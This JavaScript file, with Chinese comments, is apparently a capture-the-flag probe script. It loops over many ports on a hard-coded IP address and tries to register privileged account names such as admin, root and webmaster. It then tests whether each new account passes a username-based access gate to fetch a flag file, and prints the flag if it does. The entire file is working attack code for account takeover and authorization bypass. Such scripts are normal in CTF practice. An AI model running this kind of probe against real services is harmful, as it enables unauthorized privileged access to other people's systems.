// probe64: 实例间种子差异 —— 找 admin 可注册的实例
// 假设：若某实例没有预置 admin，且 /cos 闸门实际比对的是「用户名==admin」而非 role，
// 那么注册 admin 就能过闸。先在全部存活实例上测 admin 是否可注册。
const HOST = '110.42.47.164';
const PORTS = [32042, 32044, 32046, 32052, 32062, 32071, 32073, 32074, 32078, 32088, 32097];

const call = async (port, path, opt = {}, sid) => {
  const h = { ...(opt.headers || {}) };
  if (sid) h.cookie = `sid=${sid}`;
  try {
    const r = await fetch(`http://${HOST}:${port}${path}`, { ...opt, headers: h, signal: AbortSignal.timeout(8000) });
    const t = await r.text();
    const sc = r.headers.getSetCookie ? r.headers.getSetCookie() : [];
    const m = sc.join(';').match(/sid=([0-9a-fA-F]+)/);
    return { status: r.status, text: t, sid: m ? m[1] : null };
  } catch (e) { return { status: 0, text: 'ERR:' + e.message, sid: null }; }
};

const NAMES = ['admin', 'administrator', 'root', 'coinsheep', 'isctf', 'owner', 'webmaster', 'master'];

(async () => {
  const free = {};
  console.log('=== 存活校验 + 名字占用矩阵 ===');
  for (const port of PORTS) {
    const root = await call(port, '/');
    const alive = root.status === 200 && root.text.includes('碎碎念');
    if (!alive) { console.log(`  ${port}  ✗ 非本题实例 (${root.status})`); continue; }
    const row = [];
    for (const n of NAMES) {
      const pw = 'Pw!zz' + Math.random().toString(36).slice(2, 8);
      const r = await call(port, '/api/register', { method: 'POST', headers: { 'content-type': 'application/json' }, body: JSON.stringify({ username: n, password: pw }) });
      row.push(`${n}:${r.status}`);
      if (r.status === 200) {
        (free[port] ||= []).push(n);
        // 立刻测这个新号的 role 与 cos
        const me = await call(port, '/api/me', {}, r.sid);
        const cos = await call(port, '/cos/blog-assets-1250000000/flag-part2.txt', {}, r.sid);
        console.log(`\n  >>> ${port} 注册成功 ${n}  me=${me.text.trim()}  cos=${cos.status} len=${cos.text.length}`);
        if (cos.status === 200) console.log(`\n%%%%% FLAG PART2 (${port}/${n}) %%%%%\n${cos.text}\n`);
      }
    }
    console.log(`  ${port}  ${row.join(' ')}`);
  }
  console.log('\n可注册的名字汇总:', JSON.stringify(free, null, 1));
})();
